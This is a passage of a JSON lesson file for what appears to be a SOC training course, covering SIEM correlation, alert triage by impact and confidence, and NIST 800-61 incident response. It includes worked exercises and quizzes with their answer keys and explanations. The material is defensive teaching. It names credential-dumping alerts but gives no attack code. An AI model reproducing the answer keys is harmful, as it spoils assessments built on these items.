height=\"66\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"320\" y=\"103\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">collector</text><text x=\"320\" y=\"121\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">parse / normalize</text><line x1=\"390\" y1=\"108\" x2=\"440\" y2=\"108\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"440,108 430,103 430,113\" fill=\"hsl(217 32% 30%)\"/><rect x=\"440\" y=\"75\" width=\"160\" height=\"66\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"520\" y=\"103\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">SIEM</text><text x=\"520\" y=\"121\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">correlate / alert</text><line x1=\"600\" y1=\"108\" x2=\"640\" y2=\"108\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"640,108 630,103 630,113\" fill=\"hsl(217 32% 30%)\"/><rect x=\"640\" y=\"75\" width=\"60\" height=\"66\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"670\" y=\"113\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">SOC</text></svg>"
          },
          "recall": "SIEM = centralize, normalize, correlate, retain. Sync clocks to UTC and monitor every individual log source so silent drops do not blind you.",
          "quiz": [
            {
              "q": "In the artifact's correlated view, why is the 4688 line with -enc significant?",
              "o": [
                "-enc disables PowerShell script block logging for that process",
                "Base64-encoded command lines are a common obfuscation for downloader one-liners and deserve decoding",
                "Event 4688 only fires for encoded processes",
                "It proves the 4624 logon in the next line is malicious"
              ],
              "a": 1,
              "why": "Encoding hides intent from casual review; decode to see the command. It neither disables logging nor proves the adjacent logon.",
              "d": {
                "0": "-enc does not disable logging; the encoded command IS logged (that is the point of 4688's command-line capture); encoding hides INTENT from casual review, not the event from the SIEM.",
                "2": "4688 fires for any audited process creation, encoded or not; the encoding is content, not an audit-policy trigger.",
                "3": "One line never proves the next line's intent; the 4624 could be the user's own scheduled task. Correlation across BOTH plus egress is what builds confidence, and even then it justifies triage, not proof."
              }
            },
            {
              "q": "Firewall logs arrive 20 minutes behind endpoint logs. What breaks first?",
              "o": [
                "Storage deduplication fails on the collector",
                "Correlation rules with tight time windows; like the artifact's 7-second pairing; stop matching, and timeline accuracy degrades",
                "The SIEM cannot ingest out-of-order events at all",
                "Retention drops from 90 days to 1 day"
              ],
              "a": 1,
              "why": "Correlation assumes comparable timestamps; unsynchronized or delayed sources silently break time-window rules. NTP discipline is a detection control.",
              "d": {
                "0": "Deduplication is a storage-layer concern unrelated to event timestamps; and the artifact's failure mode (correlation stops matching) is stated in the lesson. Ask what the 20-minute skew does to a 7-second window.",
                "2": "SIEMs ingest out-of-order events routinely; the failure is subtler: the events arrive but no longer fall inside the rule's time window together. Transport is fine; alignment is broken.",
                "3": "Retention is a storage-policy property unaffected by clock skew; the lesson's failure is correlation accuracy, not data volume. Keep the axes separate."
              }
            },
            {
              "q": "Coverage review: which gap most reduces ransomware detection value?",
              "o": [
                "No DHCP audit logs retained beyond 30 days",
                "No file-server object-access audit (4663) and no EDR process telemetry from servers",
                "Mail flow logs older than 30 days archived to cold storage",
                "A weather API feed on the operations dashboard"
              ],
              "a": 1,
              "why": "Ransomware announces itself as mass file modification and unusual process behavior on servers; without those events, detection starts at encryption.",
              "d": {
                "0": "DHCP logs age out of hot storage harmlessly; the question asks which gap most reduces RANSOMWARE detection, and DHCP is context, not detection signal.",
                "2": "Mail logs in cold storage is a retention question, already handled; the gap must be a MISSING source, not an archived one.",
                "3": "A weather feed is irrelevant noise; the trap option. The lesson names the exact sources ransomware needs: server-side file-object auditing and EDR process telemetry."
              }
            },
            {
              "q": "In l1 linux you read /var/log/auth.log directly: grepping for sshd 'Accepted password' lines to see who logged in from where. The artifact's SIEM shows the Windows equivalents normalized (win:4624 with logon_type and user fields). State what the SIEM adds over the raw grep; and what the raw-log habit still contributes that the SIEM cannot.",
              "o": [
                "Nothing; normalized fields are just the same lines with different column names",
                "The SIEM normalizes across vendors (4624, sshd, VPN, cloud) into shared fields so one query spans every source and correlations chain them in time; while the raw-log habit remains essential for validation: reading the original line catches parser mangling that the normalized view hides",
                "The SIEM replaces the need to understand the underlying log format at all",
                "The raw grep is faster, so the SIEM adds only convenience for large estates"
              ],
              "a": 1,
              "why": "Normalization buys cross-source correlation; the artifact's 7-second story is impossible in any single raw log; but the normalized view is an interpretation, and the l1 skill of reading the source line is how you audit the interpretation. Detection engineers keep both habits by design.",
              "d": {
                "0": "Normalization is a semantic mapping, not a rename: 4624's logon_type, the sshd source IP and a VPN session record become comparable fields that NO raw format shares. The cross-vendor query is the actual product.",
                "2": "Backwards: parsing quality depends on understanding the source format; the engineer who cannot read the raw line cannot validate the parse or write the correlation. The l1 habit is a prerequisite, not a casualty.",
                "3": "Speed was never the axis; one grep beats one SIEM query for a single host; the SIEM's value is spanning 40 sources and chaining them in time, which no grep can do. The option answers a question nobody asked."
              }
            }
          ]
        },
        {
          "id": "triage",
          "title": "Detection, triage & the SOC model",
          "mins": 11,
          "puzzle": {
            "q": "The artifact's queue has 4814: 'impossible travel: vpn r.diaz (Dublin 8 min after Brasilia)' at P2. A tier-1 analyst works top-to-bottom by arrival, spends 40 minutes on the P3 adware first, escalates 4814 to tier 2 with 'cannot verify', and the domain-controller lsass alert (4812, P1) waits. Two ordering principles were violated. Name them both.",
            "hint": "Priority is impact times confidence; and one of these alerts is checkable in a minute using an IAM lesson you already have.",
            "answer": "First, arrival-order processing instead of priority ranking: 4812 (lsass dump on a DC) is high impact, high confidence and should precede everything. Second, escalation without verification: 4814 is checkable in one minute against VPN gateway egress geography; and the IAM lesson's coverage export shows r.diaz enrolled in SMS, a factor tied to SIM-swap-prone phones, which raises (not settles) the suspicion and shapes the check. Triage spends analyst hours where impact and confidence intersect, with evidence gathered before escalation."
          },
          "analogy": {
            "model": "Triage is an emergency department: the chest pain in the corner outranks the sprained ankle that arrived first, and the nurse's job is a two-minute assessment (vitals, history) that decides who sees the doctor now.",
            "breaks": "An ED's vitals are standardized and instant; SOC 'vitals' differ per alert class; an identity alert needs VPN geo data, an endpoint alert needs the host; so the assessment is a per-class skill, not one universal check. And the ED turns patients away by capacity; a queue can also be TUNED (auto-close known-harmless variants); a lever hospitals lack, and the one that actually shrinks the pile."
          },
          "practice": {
            "worked": "Rank the artifact's queue by impact times confidence, narrating each: 4812; lsass access via comsvcs.dll on DC-01: credential dumping on the domain's keys, high impact, behavioral EDR detection, high confidence. 4814; impossible travel: plausible impact, low immediate confidence pending the VPN-geo check. 4813; adware: low impact, moderate confidence. 4815; already documented closed-FP: not a queue item at all. State your work order and the one-minute check each alert gets before escalation.",
            "step2": "For 4814 you may run ONE query before touching the account. What do you query, what result clears the alert, and what result escalates it?",
            "step2sol": "Query the VPN concentrator's egress/geo logs for r.diaz's sessions in the window: if Dublin is a concentrator exit node (user connected via VPN whose egress is Dublin), the alert clears as a VPN artifact. If the Dublin login bypassed the VPN (direct IdP auth from a Dublin IP) while Brasília was active; and especially combined with any MFA or forwarding change; escalate to the identity-response runbook.",
            "step3": "4812 is confirmed real. Finish the prioritized response: state the immediate action, the evidence you preserve, and the one documentation rule that keeps the queue honest; for 4812, 4813 and 4814 respectively.",
            "step3sol": "4812: isolate DC-01, preserve memory (lsass access is in-progress credential theft), start the IR lifecycle; do not reboot first. 4813: tune the rule (auto-close known-harmless installer variants, alert on persistence or execution) and document the tuning decision. 4814: record the disposition with the VPN-geo evidence attached; closed-FP or escalated; because undocumented closures re-run tomorrow; every closure carries a reason code.",
            "blank": "Blank slate: your SOC's MTTA is 45 minutes and the queue is 300 alerts per shift. Write the triage redesign; the priority rubric (impact and confidence axes with concrete examples), the per-class one-minute checks, and the tuning loop with its metric; that gets MTTA under 10 minutes without hiring, and name the leading indicator that warns you before the next miss."
          },
          "critique": {
            "brief": "A teammate proposes this 'triage efficiency' change. Queue metrics improve immediately; six weeks later a real intrusion is missed. Find the conceptual flaw.",
            "code": "# nightly queue hygiene job\nfor alert in open_alerts:\n    if alert.severity &gt;= P3 and age_hours &gt; 4:\n        auto_close(alert, reason=\"aged out\")\n# comment: \"keeps the queue under 100 - analysts focus on fresh P1/P2\"",
            "fix": "The flaw is auto-closing on AGE: aging out is a bookkeeping action wearing a triage decision's clothes; a P3 that sits four hours may be the quiet first stage of the intrusion, and bulk-closing it destroys both the signal and the audit trail. The broken assumption is that a small queue equals a well-run SOC. Fix: rank by impact times confidence (never arrival or age), route P3+ aging to a documented review with a reason code, and measure precision per rule so volume falls by TUNING, not by expiry."
          },
          "intro": "<p>A <strong>SOC</strong> (Security Operations Center) gets far more alerts than analysts can chase at once. <strong>Triage</strong> is the skill of sorting the queue by <strong>impact x confidence</strong>, verifying evidence before taking action, and escalating real incidents cleanly from Tier 1 to Tier 2/3.</p>",
          "explain": "<div class=\"explain\"><h4>How to prioritize a busy alert queue</h4><p>Do not work alerts strictly from oldest to newest. Rank by <strong>blast radius (impact)</strong> and <strong>signal quality (confidence)</strong>:</p><ul><li><strong>P1 (Immediate)</strong>: high-confidence credential theft or code execution on crown jewels (for example, dumping LSASS memory on a Domain Controller <code>DC-01</code>).</li><li><strong>P2 (Urgent)</strong>: suspicious identity alerts like 'impossible travel' (VPN logins from Dublin and Brasilia 8 minutes apart). Verify quickly: could it be a corporate VPN exit node or a stolen session?</li><li><strong>P3/P4 (Lower)</strong>: routine port scans or policy warnings.</li></ul><h4>SOC tiers at a glance</h4><ul><li><strong>Tier 1</strong>: monitors the queue, enriches alerts, filters false positives, escalates real threats.</li><li><strong>Tier 2</strong>: deep-dive investigation, containment, and incident response.</li><li><strong>Tier 3</strong>: threat hunting, malware analysis, and writing new detection rules.</li></ul><h4>Common traps</h4><ul><li>Never auto-close aging alerts as 'false positive' just to clean the queue; silent auto-closure hides real slow-moving attacks.</li></ul></div>",
          "simple": {
            "title": "Impact ranking",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">ALERTS</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">RANK</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">WORK TOP</text></svg>"
          },
          "artifact": {
            "caption": "SOC queue snapshot, 09:00",
            "type": "table",
            "body": "id     sev  alert                                          status\n4812   P1   EDR: lsass dump via comsvcs.dll on DC-01        new\n4813   P3   PUA: win32/installcore (adware) on WS-2210      new\n<span class=\"hl\">4814   P2   impossible travel: vpn r.diaz (Dublin 8 min after Brasilia)</span>  new\n4815   P4   http 404 spike from scanner 10.9.4.20           closed-FP",
            "notes": "<p><span class=\"an\">Read</span>4812 first: credential dumping on a domain controller is high impact and high confidence. 4814 is plausible but checkable in a minute; VPN egress geography routinely makes legitimate travel look impossible. 4815 is already documented as a false positive; re-closing it without tuning the rule is how queues rot.</p>"
          },
          "recall": "Triage by impact x confidence, not arrival order. Credential theft on critical servers comes first, and never auto-close unreviewed alerts.",
          "quiz": [
            {
              "q": "In the artifact's queue, which alert do you work first and why?",
              "o": [
                "4814; identity alerts always outrank endpoint alerts",
                "4812; lsass access on a domain controller implies likely credential theft with domain-wide blast radius",
                "4813; adware is a common initial entry for ransomware",
                "4815; threshold alerts indicate active scanning of the estate"
              ],
              "a": 1,
              "why": "Impact x confidence puts DC credential dumping on top; adware and 404 noise wait, and the VPN alert gets a one-minute geo check.",
              "d": {
                "0": "Identity alerts do not automatically outrank endpoint alerts; 4812 IS the top alert here, but because of impact times confidence (DC credential dumping), not its category. Rank the specific evidence, not the class.",
                "2": "Adware as an initial entry is possible but low-probability and low-impact; it does not outrank an active lsass dump on a domain controller under any weighting. The severity assignment already reflects this.",
                "3": "A 404 spike from one scanner is threshold noise, already documented as closed-FP; reopening it without tuning the rule is how queues rot. It is not a queue item."
              }
            },
            {
              "q": "For 4814, the user logs in from Dublin 8 minutes after a Brasília session. Best first check?",
              "o": [
                "Disable the account pending full forensic capture",
                "VPN gateway egress/geo data and recent user activity; concentrator locations routinely fake impossible travel",
                "Reboot the VPN concentrator to clear stale sessions",
                "Permanently allowlist both IP addresses in conditional access"
              ],
              "a": 1,
              "why": "Impossible-travel rules are noisy around VPN egress; compare against gateway telemetry before acting on the identity.",
              "d": {
                "0": "Disabling the account before verification is acting on unverified signal; wrongly disabling an executive account is its own incident, the lesson says. Verify first; the check is one minute.",
                "2": "Rebooting the concentrator clears sessions fleet-wide and answers nothing; the question is where r.diaz's Dublin session EGRESS was, which is a log query, not an infrastructure restart.",
                "3": "Permanent allowlisting of both IPs hardens the alert into blindness; future genuine compromises from those geographies would be suppressed. Tuning is scoped and documented, never blanket."
              }
            },
            {
              "q": "The same adware alert (4813) fires 30 times a week. Professional response?",
              "o": [
                "Raise its severity to P2 until it is investigated properly",
                "Tune: auto-close known-harmless variants, alert only on execution or persistence, and document the decision",
                "Create a suppress-all rule for PUA detections estate-wide",
                "Escalate every instance to tier 2 for manual review"
              ],
              "a": 1,
              "why": "Tuning reduces noise while keeping signal; alert on the behavior that matters. Blanket suppression and manual escalation both scale badly.",
              "d": {
                "0": "Raising severity to attract attention is severity inflation; it corrupts the ranking the whole SOC depends on and treats the symptom. Fix the rule, not the number.",
                "2": "A suppress-all PUA rule trades coverage for quiet; the lesson's 'blanket suppression' anti-pattern; some PUA detections DO matter. Auto-close the known-harmless variants specifically.",
                "3": "Escalating all 30 instances to tier 2 costs analyst hours on a known pattern; escalation is for verified signal, and tuning is the professional response. Scale the decision, not the manual review."
              }
            },
            {
              "q": "Alert 4814 concerns r.diaz; the same user whose row in the IAM lesson's MFA coverage export read 'SMS,yes'. Use that cross-lesson fact: how does knowing r.diaz's enrolled factor shape the triage of this impossible-travel alert?",
              "o": [
                "It doesn't; the factor is unrelated to network geo-location",
                "SMS is the factor most exposed to SIM-swap hijacking, which is a documented cause of legitimate-looking logins from unexpected geographies; so the check list grows: after VPN-geo verification, review recent SIM/carrier activity and any MFA changes on the account before either closing or escalating",
                "SMS MFA makes impossible travel impossible, since codes require the phone",
                "The factor means the alert should be auto-escalated, since SMS users are always compromised"
              ],
              "a": 1,
              "why": "Cross-referencing the identity lesson's data turns a generic geo-check into a targeted one: SIM swap and factor-relay attacks both produce geographically odd logins that pass authentication. The factor does not decide the alert; it decides which CHECKS join the one-minute verification.",
              "d": {
                "0": "The factor is identity-layer context and the alert is an identity-layer anomaly; the whole point of cross-referencing the coverage export. Claiming irrelevance discards free evidence.",
                "2": "SMS codes are relayable in real time and the phone number is portable by SIM swap; neither property prevents logins from odd geographies; both ENABLE plausible-looking ones. The option inverts the factor's known weakness.",
                "3": "Auto-escalation on factor type is severity inflation; the exact practice the lesson says corrupts the ranking everyone relies on. The factor informs the check, not the priority."
              }
            }
          ]
        },
        {
          "id": "ir",
          "title": "Incident response lifecycle (NIST 800-61)",
          "mins": 12,
          "puzzle": {
            "q": "The artifact's timeline shows containment at 04:10 (hosts isolated, DA disabled, sessions revoked) and reimaging starting 11/22. A responder proposes accelerating: 'Start reimaging at 04:30; the hosts are isolated anyway, and rebuilding is the slow part.' The IR lead refuses. What does reimaging at 04:30 destroy that the 11/22 start preserved?",
            "hint": "The isolated hosts are the only copy of the attacker's tradecraft; ask what the RCA on 11/29 needed from them.",
            "answer": "Evidence: the compromised hosts' memory, process lists, persistence mechanisms, and the malware samples the post-incident analysis used to identify the entry vector (which fed the RCA's actions: patch the VPN CVE, add MFA, isolate backups). Reimaging at 04:30 would have erased the artifacts before capture, turning a root-caused incident into a recurring mystery; containment isolates WITHOUT destroying, which is why it precedes eradication."
          },
          "analogy": {
            "model": "Incident response is firefighting: stop the spread (containment) before renovation (eradication), keep the burned wiring for the fire investigator, and the post-fire review is what changes the building code.",
            "breaks": "Fire destroys evidence as it spreads; IR must fight the fire while PRESERVING it; the order-of-volatility capture (memory before power-off) has no firefighting equivalent, because water is not part of the evidence. And buildings do not fight back: a live attacker adapts during your response, which is why containment runs in parallel with analysis rather than after it."
          },
          "practice": {
            "worked": "Walk the artifact timeline phase by phase: preparation (playbooks tested 11/02, EDR baselines) paid off in speed; detection and analysis (02:14 alert, 03:00 scope: 3 hosts, 1 DA credential) shows scoping BEFORE action; containment (04:10: isolate, disable, revoke) stops access while preserving state; eradication and recovery (11/22: reimage from golden image, restore verified 11/20 backup); post-incident (RCA 11/29 with actions feeding preparation). Narrate why the 03:00-to-04:10 gap; 70 minutes of scoping; was investment, not delay.",
            "step2": "You take the 02:14 alert. You only need the first three actions, in order, and the reason each precedes the next.",
            "step2sol": "Capture volatile evidence from the suspected hosts (memory, connections); it dies at power-off; isolate the hosts at the switch; containment without destruction; disable the implicated DA account and revoke sessions; access removal that does not tip off via reimage. Each step preserves what the next would destroy.",
            "step3": "Containment is done. Finish the sequence: for (a) eradication, (b) recovery, (c) the post-incident review; state the completion criterion that gates the NEXT phase, and the one way each phase feeds preparation.",
            "step3sol": "(a) Eradication completes when no persistence mechanism, rogue account or vulnerable entry path remains; verified by scan and by the vulnerability fix, not by 'we deleted the malware'. (b) Recovery completes in stages with monitoring for re-infection between each. (c) The review lands concrete actions; patches, new detections, playbook changes; INTO preparation before the next incident, with owners and dates; an RCA that dies in an appendix failed its phase.",
            "blank": "Blank slate: your org has never run a tabletop. Write the exercise; the scenario, the injects, the roles, the measurement (which phase times you record), and the after-action format; that in one afternoon exposes the sequencing and communication gaps NIST 800-61 exists to prevent, and produces three preparation actions with owners."
          },
          "critique": {
            "brief": "A teammate drafts this 'fast containment' runbook step. It shaves 20 minutes off containment and quietly breaks the investigation. Find the conceptual flaw.",
            "code": "# suspected ransomware - contain fast\n1. power_off(host)               # freeze everything\n2. snapshot_storage(host)\n3. disable_ad_account(user)\n4. reimage(host) from golden image\n# comment: \"one pass, no reboots later, fastest possible containment\"",
            "fix": "The flaw is step 1's order: powering off destroys volatile evidence; process lists, network connections, loaded modules, memory containing the malware and keys; before anything is captured, and step 4's immediate reimage erases the disk artifacts the RCA needs to find patient zero and the entry vector. The broken assumption is that 'freeze' equals power-off. Fix: capture memory and live state FIRST (order of volatility), then isolate at the network while the host keeps running, image the disk, and only then reimage; with the evidence chain-of-custody recorded."
          },
          "intro": "<p><strong>NIST SP 800-61</strong> defines the standard four-stage Incident Response lifecycle: <strong>Preparation</strong>, <strong>Detection &amp; Analysis</strong>, <strong>Containment, Eradication &amp; Recovery</strong>, and <strong>Post-Incident Activity</strong>. Following the order matters: if you wipe or power off a host too early, you destroy the evidence you need to find out how the attacker got in.</p>",
          "explain": "<div class=\"explain\"><h4>The four NIST 800-61 phases</h4><ol><li><strong>Preparation</strong>: build playbooks, test backups, verify logging, and keep emergency contacts ready BEFORE an incident happens.</li><li><strong>Detection &amp; Analysis</strong>: confirm the incident, measure scope (which hosts and accounts are affected), and preserve evidence.</li><li><strong>Containment, Eradication &amp; Recovery</strong>: stop the bleeding first (isolate hosts, disable compromised accounts, revoke tokens), then remove malware/persistence (eradicate), then rebuild cleanly and monitor closely (recover).</li><li><strong>Post-Incident Activity (Lessons Learned)</strong>: hold a blameless review to fix the root cause and improve detections so it does not happen again.</li></ol><h4>Order of volatility</h4><p>Powering off a suspected compromised machine wipes RAM (running malware, encryption keys, active network connections). Isolate the host from the network first and capture memory/logs before shutting down or reimaging.</p><h4>Common traps</h4><ul><li>Starting eradication (wiping/reimaging) before containment and scoping lets the attacker stay active on another host you missed.</li></ul></div>",
          "simple": {
            "title": "Respond in order",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">PREPARE</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">CONTAIN</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">LEARN</text></svg>"
          },
          "artifact": {
            "caption": "INC-2026-1121 mapped to NIST phases",
            "type": "table",
            "body": "Preparation            playbooks + contacts tested 11/02; EDR baselines current\n<span class=\"hl\">Detection &amp; Analysis    11/21 02:14 SIEM correlation alert; 03:00 scope = 3 hosts, 1 DA credential</span>\nContainment            04:10 hosts isolated at switch; DA account disabled; sessions revoked\nEradication &amp; Recovery 11/22 2 hosts reimaged from golden image; restore from 11/20 backup; verified clean\nPost-Incident          RCA 11/29 -&gt; actions: patch VPN CVE, phishing-resistant MFA, backup isolation",
            "notes": "<p><span class=\"an\">Read</span>Containment before eradication: isolate, disable, revoke; <strong>then</strong> reimage and restore, or the attacker's standing access undoes the cleanup. Every post-incident action names a phase-1 gap the next preparation cycle should close.</p>"
          },
          "diagram": {
            "title": "NIST 800-61 lifecycle",
            "svg": "<svg viewBox=\"0 0 720 200\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"60\" width=\"150\" height=\"60\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"95\" y=\"86\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">Preparation</text><text x=\"95\" y=\"104\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">playbooks, baselines</text><line x1=\"170\" y1=\"90\" x2=\"210\" y2=\"90\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"210,90 200,85 200,95\" fill=\"hsl(217 32% 30%)\"/><rect x=\"210\" y=\"60\" width=\"150\" height=\"60\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"285\" y=\"86\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">Detection &amp;</text><text x=\"285\" y=\"104\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">Analysis</text><line x1=\"360\" y1=\"90\" x2=\"400\" y2=\"90\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"400,90 390,85 390,95\" fill=\"hsl(217 32% 30%)\"/><rect x=\"400\" y=\"60\" width=\"170\" height=\"60\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"485\" y=\"86\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">Containment,</text><text x=\"485\" y=\"104\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">Eradication, Recovery</text><line x1=\"570\" y1=\"90\" x2=\"600\" y2=\"90\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"600,90 590,85 590,95\" fill=\"hsl(217 32% 30%)\"/><rect x=\"600\" y=\"60\" width=\"100\" height=\"60\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"650\" y=\"86\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">Post-Incident</text><text x=\"650\" y=\"104\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">lessons learned</text><line x1=\"650\" y1=\"120\" x2=\"650\" y2=\"165\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"650\" y1=\"165\" x2=\"95\" y2=\"165\" stroke=\"hsl(217 32% 30%)\"/><line x1=\"95\" y1=\"165\" x2=\"95\" y2=\"130\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"95,130 90,140 100,140\" fill=\"hsl(217 32% 30%)\"/><text x=\"372\" y=\"160\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">lessons feed preparation</text></svg>"
          },
          "recall": "Prepare -> Detect & Analyze -> Contain, Eradicate & Recover -> Lessons Learned. Isolate and capture volatile evidence before powering off or reimaging.",
          "quiz": [
            {
              "q": "In the artifact timeline, why disable the DA account and revoke sessions before reimaging any host?",
              "o": [
                "Disabled accounts make reimaging faster",
                "Active credentials and sessions are the attacker's foothold; cleanup without revoking them invites re-entry",
                "EDR cannot run while a DA session is open",
                "The backup restore job requires the account to be disabled"
              ],
              "a": 1,
              "why": "Eradication removes the malware; containment removes the access. Skipping the second makes the first temporary.",
              "d": {
                "0": "Disabled accounts do not accelerate reimaging; the sequencing exists because the ATTACKER's access, not the imaging process, is what containment removes. Read the option's mechanism for the actual dependency.",
                "2": "EDR runs regardless of interactive DA sessions; and nothing in the timeline ties the reimage to session state. The dependency is attacker access, not tooling.",
                "3": "The restore job's requirements are engineering details; the timeline's logic is containment-before-eradication, and the option invents a technical gate that explains nothing about ordering."
              }
            },
            {
              "q": "Responders power off three suspected hosts to 'freeze the evidence'. What is lost?",
              "o": [
                "Nothing; a disk image captures all relevant evidence",
                "Volatile evidence: process lists, network connections, loaded modules, memory contents",
                "Only the MFT and USN journal entries",
                "The 4624/4625 authentication event history"
              ],
              "a": 1,
              "why": "Memory and live state vanish at power-off; capture RAM and network state first, then image disk; order of volatility.",
              "d": {
                "0": "A disk image captures the disk; memory, live connections and loaded modules exist only in RAM and kernel state, which vanish at power-off. The option's 'nothing' is the trap.",
                "2": "The MFT and USN journal are ON-DISK structures that survive power-off; listing them as losses inverts what volatile means. Enumerate what RAM holds.",
                "3": "Authentication event history is in the Windows event log on disk; durable. The losses are the in-memory state the responder never captured."
              }
            },
            {
              "q": "For post-incident actions to have any effect, where must they land?",
              "o": [
                "In the RCA appendix, ready for the next annual audit",
                "In preparation: playbooks, detections, patching and training; before the next incident",
                "In next cycle's capital budget request",
                "In the ticketing system as P4 backlog items"
              ],
              "a": 1,
              "why": "The lifecycle only improves through the preparation phase; unread RCAs and P4 backlog are where lessons go to die.",
              "d": {
                "0": "The RCA appendix is where lessons go to die; the lifecycle closes only when actions land in preparation (playbooks, detections, patching, training) BEFORE the next incident.",
                "2": "A capital-budget request defers action to a funding cycle; lessons must land in operational preparation, not in next year's wishlist.",
                "3": "P4 backlog items are the graveyard the lesson names; unowned, unprioritized, unreviewed. The feedback loop needs owners and dates."
              }
            },
            {
              "q": "The artifact's containment step reads 'hosts isolated at switch'. From the segmentation lesson: name the exact mechanism that achieves this on a VLAN network, and the one property that makes switch-level isolation better than host-level firewall changes for containment; plus the property that makes it WORSE.",
              "o": [
                "The switch ACLs the host's IP; better because switches are faster than host firewalls; worse because switches are harder to configure",
                "Isolation = moving the host's switch port into an isolated/quarantine VLAN (or disabling the port), so all inter-zone traffic dies at layer 2; better because it is centralized, attacker-resistant (no host agent to disable) and instant; worse because it cuts the host's OWN visibility too, so live response and evidence collection over the network must happen before or around the isolation",
                "Isolation = blocking the host's IP at the perimeter firewall; better because one rule does it; worse because nothing",
                "Isolation = powering the host off; better because it is certain; worse because it is slow"
              ],
              "a": 1,
              "why": "The segmentation lesson's choke-point model is exactly what IR reuses: the quarantine VLAN is a pre-built least-privilege zone. Central enforcement resists a compromised host un-hooking its own protection; the host-agent weakness; at the cost of cutting your own access for live forensics, which is why the order-of-volatility capture precedes the port move.",
              "d": {
                "0": "Speed was never the property that matters; resistance to tampering and centralization are. And 'switches are harder to configure' is not the trade-off; losing network access for live response is.",
                "2": "A perimeter ACL leaves the host reachable laterally within its own segment; the attacker's east-west position survives, which is the whole problem containment must end. And 'worse because nothing' is a giveaway of an unfilled blank.",
                "3": "Power-off is the runbook step the lesson explicitly warns against; it destroys volatile evidence; and it is FASTER than reconfiguration only in the sense that destruction is quick. Both halves are wrong."
              }
            }
          ]
        },
        {
          "id": "soar",
          "title": "Playbooks, SOAR & metrics",
          "mins": 11,
          "puzzle": {
